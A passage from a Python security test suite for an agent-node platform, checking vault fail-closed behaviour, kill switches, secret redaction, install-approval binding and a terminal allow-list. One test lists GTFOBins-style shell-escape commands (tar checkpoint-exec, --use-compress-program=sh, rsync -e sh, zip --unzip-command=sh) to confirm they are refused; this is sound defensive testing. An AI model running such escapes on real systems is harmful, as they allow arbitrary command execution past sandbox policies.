            "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg=="
        )
        png_sha = hashlib.sha256(png_bytes).hexdigest()
        res_body = json.dumps({
            "status": "COMPLETED",
            "url": "https://example.com/",
            "screenshot_sha256": png_sha,
            "screenshot_png_b64": base64.b64encode(png_bytes).decode("ascii"),
            "masked_sensitive_fields": True,
        }).encode("utf-8")
        st_r, r_r = self._http("POST", f"/api/coworker/nodes/tasks/{tid}/result", headers=_sign_ed25519(pair["node_id"], pair["node_key"], priv, res_body), raw_bytes=res_body)
        self.assertEqual(st_r, 200, r_r)
        self.assertTrue(r_r.get("record_doc_id"), f"Screenshot was not stored in Records Evidence: {r_r}")

        # Verify screenshot metadata recorded & base64 stripped from task result_json
        _, shots = self._http("GET", "/api/coworker/nodes/screenshots", token=tok, company_id=cid)
        shot_row = next((s for s in (shots.get("screenshots") or []) if s.get("task_id") == tid), None)
        self.assertIsNotNone(shot_row, shots)
        self.assertEqual(shot_row.get("content_sha256"), png_sha)
        self.assertEqual(shot_row.get("record_doc_id"), r_r["record_doc_id"])
        self.assertGreater(float(shot_row.get("expires_at", 0)) - float(shot_row.get("created_at", 0)), 86400.0)

        _, tasks = self._http("GET", "/api/coworker/nodes/tasks", token=tok, company_id=cid)
        t_row = next((t for t in (tasks.get("tasks") or []) if t.get("task_id") == tid), {})
        self.assertNotIn("screenshot_png_b64", json.dumps(t_row))

        # Metadata-only screenshot (no PNG bytes) must report PARTIAL
        st_q2, rq2 = self._http("POST", "/api/coworker/nodes/tasks", {
            "capability": "browser", "action_type": "browser.screenshot",
            "payload": {"url": "https://example.com/"},
        }, token=tok, company_id=cid)
        self.assertEqual(st_q2, 201, rq2)
        res_meta = json.dumps({
            "status": "COMPLETED", "url": "https://example.com/",
            "screenshot_sha256": png_sha,
        }).encode("utf-8")
        st_m, r_m = self._http("POST", f"/api/coworker/nodes/tasks/{rq2['task_id']}/result", headers=_sign_ed25519(pair["node_id"], pair["node_key"], priv, res_meta), raw_bytes=res_meta)
        self.assertEqual(st_m, 200, r_m)
        self.assertEqual(r_m.get("evidence_status"), "PARTIAL", r_m)

    # 14. Item 6: Vaults fail closed without key + repo grep for hardcoded fallbacks
    def test_14_vault_fail_closed_and_repo_key_fallback_grep(self) -> None:
        from unittest.mock import patch
        from core.vault.vault import OriginBoundSecretVault
        from core.secret_vault import SecretVault

        for env_name in ("production", "staging", ""):
            for allow_dev in ("0", "1"):
                clean = {
                    k: v for k, v in os.environ.items()
                    if k not in ("KMS_MASTER_KEY", "SECRET_VAULT_KEY", "ZONATA_ENV", "APP_ENV", "ZONATA_ALLOW_DEV_VAULT_KEY")
                }
                clean["APP_ENV"] = env_name
                clean["ZONATA_ALLOW_DEV_VAULT_KEY"] = allow_dev
                with patch.dict(os.environ, clean, clear=True):
                    with self.assertRaises(RuntimeError, msg=f"OriginBoundSecretVault must fail closed env={env_name!r} dev={allow_dev}") as ctx1:
                        OriginBoundSecretVault()
                    self.assertIn("NOT_CONFIGURED", str(ctx1.exception))
                    with self.assertRaises(RuntimeError, msg=f"SecretVault must fail closed env={env_name!r} dev={allow_dev}") as ctx2:
                        SecretVault(tenant_id=self.tenant_a["tenant_id"])
                    self.assertIn("NOT_CONFIGURED", str(ctx2.exception))

        # Explicit dev env + explicit flag succeeds with ephemeral key
        dev_env = {
            k: v for k, v in os.environ.items()
            if k not in ("KMS_MASTER_KEY", "SECRET_VAULT_KEY", "ZONATA_ENV")
        }
        dev_env["APP_ENV"] = "development"
        dev_env["ZONATA_ALLOW_DEV_VAULT_KEY"] = "1"
        with patch.dict(os.environ, dev_env, clear=True):
            v1 = OriginBoundSecretVault()
            v2 = SecretVault(tenant_id=self.tenant_a["tenant_id"])
            self.assertIsNotNone(v1)
            self.assertIsNotNone(v2)

        # Repo grep for hardcoded key-like fallbacks
        import re as _re
        pat = _re.compile(r"sovereign_production_vault_master_key|default_zonata_secret|master_key\s*=\s*.*or\s*[\"'][A-Za-z0-9_!@#$%^&*-]{16,}[\"']|VAULT_KEY[\"']\s*,\s*[\"'][A-Za-z0-9_!@#$%^&*-]{16,}[\"']")
        hits = []
        for target in (pathlib.Path(ROOT, "core/vault"), pathlib.Path(ROOT, "core/secret_vault.py"), pathlib.Path(ROOT, "core/coworker"), pathlib.Path(ROOT, "coworker_node")):
            files = [target] if target.is_file() else list(target.rglob("*.py"))
            for fp in files:
                txt = fp.read_text(encoding="utf-8", errors="ignore")
                if pat.search(txt):
                    hits.append(str(fp.relative_to(ROOT)))
        self.assertEqual(hits, [], f"Hardcoded key-like fallback found in: {hits}")

    # 15. Item 7: Kill switch fails closed on exception and when active
    def test_15_kill_switch_fails_closed(self) -> None:
        from unittest.mock import patch
        from core.coworker.node_policy import evaluate_node_task_policy
        from core.killswitch_matrix import KillSwitchMatrix, KillSwitchLevel

        with patch.object(KillSwitchMatrix, "is_activated", side_effect=RuntimeError("db down")):
            with self.assertLogs("zonata.coworker.policy", level="ERROR"):
                verdict = evaluate_node_task_policy(
                    tenant_id=self.tenant_a["tenant_id"],
                    company_id=self.tenant_a["company_id"],
                    capability="terminal",
                    action_type="terminal.exec",
                    payload={"command": "echo hi"},
                )
        self.assertFalse(verdict.allowed, f"Kill switch error must fail closed: {verdict}")
        self.assertEqual(verdict.status, "KILL_SWITCH", verdict)
        self.assertEqual(verdict.code, "KILL_SWITCH_CHECK_FAILED", verdict)

        ks = KillSwitchMatrix(tenant_id=self.tenant_a["tenant_id"])
        sw_id = ks.activate(KillSwitchLevel.COMPANY, self.tenant_a["company_id"], "adv test halt")
        try:
            verdict2 = evaluate_node_task_policy(
                tenant_id=self.tenant_a["tenant_id"],
                company_id=self.tenant_a["company_id"],
                capability="terminal",
                action_type="terminal.exec",
                payload={"command": "echo hi"},
            )
            self.assertFalse(verdict2.allowed, verdict2)
            self.assertEqual(verdict2.code, "KILL_SWITCH_ACTIVE", verdict2)
        finally:
            ks.deactivate(sw_id)

    # 16. Item 8: Capability & action mismatch denied
    def test_16_capability_action_mismatch_denied(self) -> None:
        tok, cid = self.tenant_a["token"], self.tenant_a["company_id"]
        for cap, act, pl in (
            ("browser", "terminal.exec", {"command": "echo hi"}),
            ("terminal", "browser.navigate", {"url": "https://example.com"}),
            ("terminal", "unknown.bogus", {}),
        ):
            st, res = self._http("POST", "/api/coworker/nodes/tasks", {
                "capability": cap, "action_type": act, "payload": pl,
            }, token=tok, company_id=cid)
            self.assertEqual(st, 403, f"Expected 403 for {cap}/{act}, got {st}: {res}")

    # 17. Item 9: Improvement loop redacts secrets in title, body, branch, and commit message
    def test_17_improvement_loop_redacts_secrets(self) -> None:
        from unittest.mock import patch
        from core.coworker import improvement_loop as imp_mod
        from core.coworker import github_pr as gh_mod

        canary_test = "ghp_CANARYtitleSECRET1234567890"
        canary_err = "sk-CANARYerrorSECRET1234567890abcdef"
        captured = {}

        def fake_pr(**kwargs):
            captured.update(kwargs)
            return {"success": True, "status": "PR_OPENED", "pr_url": "https://github.com/acme/allowed/pull/99"}

        with patch.object(imp_mod, "_has_model", return_value=True), \
             patch.object(imp_mod, "_setting", side_effect=lambda k, t, c, d: True if k == "self_improvement_enabled" else ("acme/allowed" if k == "self_improvement_repo" else d)), \
             patch.object(gh_mod, "create_branch_commit_and_pr", side_effect=fake_pr):
            res = imp_mod.run_improvement_loop(
                self.tenant_a["tenant_id"],
                self.tenant_a["company_id"],
                signals=[{
                    "source": "pytest",
                    "summary": f"Failure in test_{canary_test}",
                    "error_message": f"Auth failed with {canary_err}",
                    "evidence_ref": "ci:run:123",
                    "target_path": "docs/notes.md",
                }],
            )
        blob = json.dumps({"res": res, "captured": captured}, default=str)
        self.assertNotIn(canary_test, blob, f"Canary leaked in improvement loop: {blob}")
        self.assertNotIn(canary_err, blob, f"Canary leaked in improvement loop: {blob}")
        self.assertTrue(captured.get("title"), "Expected PR creation to be invoked")

    # 18. Item 11: Desktop-install approval bound to tenant, company, node, package, version, expiry
    def test_18_desktop_install_approval_binding(self) -> None:
        from core.coworker.node_policy import evaluate_node_task_policy
        from core.db import db, tenant_scope as _ts

        tid_a, cid_a = self.tenant_a["tenant_id"], self.tenant_a["company_id"]
        tid_b, cid_b = self.tenant_b["tenant_id"], self.tenant_b["company_id"]
        now = time.time()

        # On SQLite, pytest's session DB is separate from the api_server subprocess DB;
        # seed matching tenant/company rows cleanly so FK constraints pass.
        if getattr(db, "dialect", "sqlite") != "postgresql":
            with db.get_connection() as conn:
                for tid, cid in ((tid_a, cid_a), (tid_b, cid_b)):
                    conn.execute("INSERT OR IGNORE INTO tenants (tenant_id, name, created_at) VALUES (?, ?, ?)", (tid, tid, now))
                    conn.execute("INSERT OR IGNORE INTO companies (company_id, tenant_id, name, industry, company_type, created_at) VALUES (?, ?, ?, 'TECH', 'NEW', ?)", (cid, tid, cid, now))
                conn.commit()

        def _insert_approval(req_id, tid, cid, node_id, app, version, expires_at, status="APPROVED"):
            desc = json.dumps({
                "action_type": "desktop.install",
                "node_id": node_id,
                "app": app,
                "version": version,
                "expires_at": expires_at,
            })
            with _ts(tid, cid), db.get_connection() as conn:
                conn.execute(
                    "INSERT INTO approvals (request_id, tenant_id, company_id, agent_id, action_desc, reason, risk_level, consequence, status, requested_at, decided_at) "
                    "VALUES (?, ?, ?, 'owner', ?, 'test', 'HIGH', 'install app', ?, ?, ?)",
                    (req_id, tid, cid, desc, status, now - 10, now - 5),
                )
                conn.commit()

        # Verify against evaluate_node_task_policy directly (and note HTTP submit_task also refuses dispatch with 501)
        _insert_approval("apr_wrong_pkg", tid_a, cid_a, "node_1", "code", "1.99.0", now + 3600)
        _insert_approval("apr_wrong_ver", tid_a, cid_a, "node_1", "chromium", "1.0.0", now + 3600)
        _insert_approval("apr_wrong_node", tid_a, cid_a, "node_other", "chromium", "130.0.0", now + 3600)
        _insert_approval("apr_wrong_tenant", tid_b, cid_b, "node_1", "chromium", "130.0.0", now + 3600)
        _insert_approval("apr_expired", tid_a, cid_a, "node_1", "chromium", "130.0.0", now - 60)
        _insert_approval("apr_valid", tid_a, cid_a, "node_1", "chromium", "130.0.0", now + 3600)

        for label, apr_id in (
            ("missing", ""),
            ("wrong_pkg", "apr_wrong_pkg"),
            ("wrong_ver", "apr_wrong_ver"),
            ("wrong_node", "apr_wrong_node"),
            ("wrong_tenant", "apr_wrong_tenant"),
            ("expired", "apr_expired"),
        ):
            v = evaluate_node_task_policy(
                tenant_id=tid_a, company_id=cid_a,
                capability="desktop", action_type="desktop.install",
                payload={"app": "chromium", "version": "130.0.0", "license_spdx": "MIT", "approval_id": apr_id},
                node_id="node_1",
            )
            self.assertFalse(v.allowed, f"Approval case '{label}' must be refused; got {v}")

        # Exact matching non-expired approval passes policy
        v_ok = evaluate_node_task_policy(
            tenant_id=tid_a, company_id=cid_a,
            capability="desktop", action_type="desktop.install",
            payload={"app": "chromium", "version": "130.0.0", "license_spdx": "MIT", "approval_id": "apr_valid"},
            node_id="node_1",
        )
        self.assertTrue(v_ok.allowed, f"Valid bound approval should pass policy; got {v_ok}")

    # 19. Item 1 (PR #67 re-check): Strict flag allow-list + tar checkpoint canary
    def test_19_terminal_flag_allowlist_and_tar_canary_exec(self) -> None:
        tok, cid = self.tenant_a["token"], self.tenant_a["company_id"]
        sys.path.insert(0, os.path.join(ROOT, "coworker_node"))
        import agent as cw_agent

        ws = pathlib.Path(self._tmp.name) / "ws_tar_canary"
        ws.mkdir(exist_ok=True)
        hello = ws / "hello.txt"
        hello.write_text("SAFE_CONTENT", encoding="utf-8")
        canary = ws / "CANARY_TAR_EXEC"
        if canary.exists():
            canary.unlink()

        pol = {
            "allowed_command_prefixes": [
                "tar", "cat", "head", "tail", "ls", "pwd", "wc", "stat",
                "echo", "date", "whoami", "uname", "df", "free", "mkdir",
                "touch", "grep", "find", "gzip", "git status", "git diff",
                "git log", "git branch",
            ],
            "denied_command_prefixes": ["mkfs"],
            "allowed_websites": [],
        }
        dangerous_tar_cmds = (
            'tar --checkpoint=1 --checkpoint-action=exec="touch CANARY_TAR_EXEC" -cf out.tar hello.txt',
            "tar -I sh -cf out.tar hello.txt",
            "tar -Ish -cf out.tar hello.txt",
            "tar --use-compress-program=sh -cf out.tar hello.txt",
            "tar --info-script=sh -cf out.tar hello.txt",
            "tar -F sh -cf out.tar hello.txt",
            "tar --rsh-command=sh -cf out.tar hello.txt",
            "tar --to-command=sh -xf out.tar",
            "tar -P -cf out.tar hello.txt",
            "tar --absolute-names -cf out.tar hello.txt",
            "tar --transform=s/a/b/ -cf out.tar hello.txt",
            "tar --files-from=hello.txt -cf out.tar",
        )
        for cmd in dangerous_tar_cmds:
            # Server must refuse with DANGEROUS_ARGUMENT_FORBIDDEN
            st_s, r_s = self._http("POST", "/api/coworker/nodes/tasks", {
                "capability": "terminal", "action_type": "terminal.exec",
                "payload": {"command": cmd},
            }, token=tok, company_id=cid)
            self.assertEqual(st_s, 403, f"Server must refuse '{cmd}'; got {st_s}: {r_s}")
            self.assertEqual(r_s.get("code"), "DANGEROUS_ARGUMENT_FORBIDDEN", f"Server wrong code for '{cmd}': {r_s}")
            # Node must refuse with DANGEROUS_ARGUMENT_FORBIDDEN and never create canary
            r_n = cw_agent._execute_task(
                {"workspace_path": str(ws)},
                {"task_id": "t_tar", "action_type": "terminal.exec", "payload": {"command": cmd}, "policy": pol},
            )
            self.assertEqual(r_n.get("status"), "REFUSED_POLICY", f"Node must refuse '{cmd}'; got {r_n}")
            self.assertEqual(r_n.get("error_code"), "DANGEROUS_ARGUMENT_FORBIDDEN", f"Node wrong code for '{cmd}': {r_n}")
            self.assertFalse(canary.exists(), f"CANARY FILE WAS CREATED by '{cmd}'!")

        # GTFOBins commands must NOT be allowed by default
        for bad_cmd in (
            "sed -e 1p hello.txt",
            "awk BEGIN{print} hello.txt",
            "sort --compress-program=sh hello.txt",
            "xargs echo",
            "env",
            "rsync -e sh hello.txt copy.txt",
            "zip -T --unzip-command=sh a.zip hello.txt",
            "find . -delete",
            "git --exec-path=. status",
        ):
            st_g, r_g = self._http("POST", "/api/coworker/nodes/tasks", {
                "capability": "terminal", "action_type": "terminal.exec",
                "payload": {"command": bad_cmd},
            }, token=tok, company_id=cid)
            self.assertEqual(st_g, 403, f"Server allowed GTFOBins command '{bad_cmd}': {st_g} {r_g}")
            r_gn = cw_agent._execute_task(
                {"workspace_path": str(ws)},
                {"task_id": "t_gtfo", "action_type": "terminal.exec", "payload": {"command": bad_cmd}, "policy": pol},
            )
            self.assertEqual(r_gn.get("status"), "REFUSED_POLICY", f"Node allowed GTFOBins command '{bad_cmd}': {r_gn}")

        # Normal in-workspace tar & cat MUST still work
        r_ok_tar = cw_agent._execute_task(
            {"workspace_path": str(ws)},
            {"task_id": "t_tar_ok", "action_type": "terminal.exec", "payload": {"command": "tar -cf out.tar hello.txt"}, "policy": pol},
        )
        self.assertEqual(r_ok_tar.get("status"), "COMPLETED", f"Normal tar failed: {r_ok_tar}")
        self.assertTrue((ws / "out.tar").exists(), "Expected out.tar to be created inside workspace")
        r_ok_cat = cw_agent._execute_task(
            {"workspace_path": str(ws)},
            {"task_id": "t_cat_ok", "action_type": "terminal.exec", "payload": {"command": "cat hello.txt"}, "policy": pol},
        )
        self.assertEqual(r_ok_cat.get("status"), "COMPLETED", r_ok_cat)
        self.assertIn("SAFE_CONTENT", str(r_ok_cat.get("output") or ""))

    # 20. Item 2 (PR #67 re-check): SettingsSecretVault fails closed + shared is_dev_environment + OpenRouter env path
    def test_20_settings_secret_vault_fails_closed_and_openrouter_env_path(self) -> None:
        from unittest.mock import patch
        from core.runtime_env import is_dev_environment
        from core.settings.errors import SecretsUnavailable
        from core.settings.secrets import KeyRing

        with tempfile.TemporaryDirectory() as key_dir:
            key_file = os.path.join(key_dir, "should_not_exist.key")
            cases = (
                ("staging", ""),
                ("", "staging"),
                ("production", ""),
                ("", "production"),
                ("", ""),
                ("unknown_env", ""),
                ("staging", "development"),  # conflict must fail closed
            )
            for app_env, zonata_env in cases:
                for allow_dev in ("0", "1"):
                    env = {
                        k: v for k, v in os.environ.items()
                        if k not in ("ZONATA_SETTINGS_MASTER_KEY", "ZONATA_ENV", "APP_ENV", "ZONATA_ALLOW_DEV_VAULT_KEY", "ZONATA_PUBLIC_GA_MODE", "ZONATA_PRODUCTION", "ZONATA_STRICT_AUTH")
                    }
                    env["ZONATA_SETTINGS_KEY_FILE"] = key_file
                    env["APP_ENV"] = app_env
                    env["ZONATA_ENV"] = zonata_env
                    env["ZONATA_ALLOW_DEV_VAULT_KEY"] = allow_dev
                    with patch.dict(os.environ, env, clear=True):
                        self.assertFalse(is_dev_environment(), f"Expected non-dev for APP_ENV={app_env!r} ZONATA_ENV={zonata_env!r}")
                        with self.assertRaises(SecretsUnavailable, msg=f"Must fail closed for APP_ENV={app_env!r} ZONATA_ENV={zonata_env!r} dev={allow_dev}") as ctx:
                            KeyRing.load()
                        self.assertIn("NOT_CONFIGURED", str(ctx.exception))
                        self.assertFalse(os.path.exists(key_file), f"Key file was auto-generated for APP_ENV={app_env!r} ZONATA_ENV={zonata_env!r} dev={allow_dev}!")

            # Explicit development + explicit dev flag allows auto-key (0600)
            dev_env = {
                k: v for k, v in os.environ.items()
                if k not in ("ZONATA_SETTINGS_MASTER_KEY", "ZONATA_ENV", "APP_ENV", "ZONATA_PUBLIC_GA_MODE", "ZONATA_PRODUCTION", "ZONATA_STRICT_AUTH")
            }
            dev_env["ZONATA_SETTINGS_KEY_FILE"] = key_file
            dev_env["APP_ENV"] = "development"
            dev_env["ZONATA_ALLOW_DEV_VAULT_KEY"] = "1"
            with patch.dict(os.environ, dev_env, clear=True):
                self.assertTrue(is_dev_environment())
                ring = KeyRing.load()
                self.assertIsNotNone(ring.current.key)
                self.assertTrue(os.path.exists(key_file))
                self.assertEqual(os.stat(key_file).st_mode & 0o077, 0)

        # OpenRouter env var path still works when SettingsSecretVault is NOT_CONFIGURED
        from core.llm_runtime import LLMRuntime
        or_env = {
            k: v for k, v in os.environ.items()
            if k not in ("ZONATA_SETTINGS_MASTER_KEY", "ZONATA_ENV", "APP_ENV", "ZONATA_ALLOW_DEV_VAULT_KEY")
        }
        or_env["APP_ENV"] = "staging"
        or_env["ZONATA_LLM_PROVIDER"] = "openrouter_free"
        or_env["OPENROUTER_API_KEY"] = "sk-or-v1-env-fallback-path-test-key"
        with patch.dict(os.environ, or_env, clear=True):
            cfg = LLMRuntime().resolve_config(tenant_id=self.tenant_a["tenant_id"], company_id=self.tenant_a["company_id"])
            self.assertEqual(cfg.get("api_key"), "sk-or-v1-env-fallback-path-test-key")

    # 21. Item 3 (PR #67 re-check): BenchmarkVault fails closed without key
    def test_21_benchmark_vault_fails_closed(self) -> None:
        from unittest.mock import patch
        from core.benchmarks.vault import BenchmarkVault

        for env_name in ("staging", "production", ""):
            clean = {
                k: v for k, v in os.environ.items()
                if k not in ("BENCHMARK_VAULT_KEY", "APP_ENV", "ZONATA_ENV", "ZONATA_ALLOW_DEV_VAULT_KEY")
            }
            clean["APP_ENV"] = env_name
            with patch.dict(os.environ, clean, clear=True):
                with self.assertRaises(RuntimeError, msg=f"BenchmarkVault must fail closed for APP_ENV={env_name!r}") as ctx:
                    BenchmarkVault()
                self.assertIn("NOT_CONFIGURED", str(ctx.exception))

        v = BenchmarkVault(master_encryption_key=b"test-explicit-benchmark-key-32b!")
        self.assertIsNotNone(v)


if __name__ == "__main__":
    unittest.main()
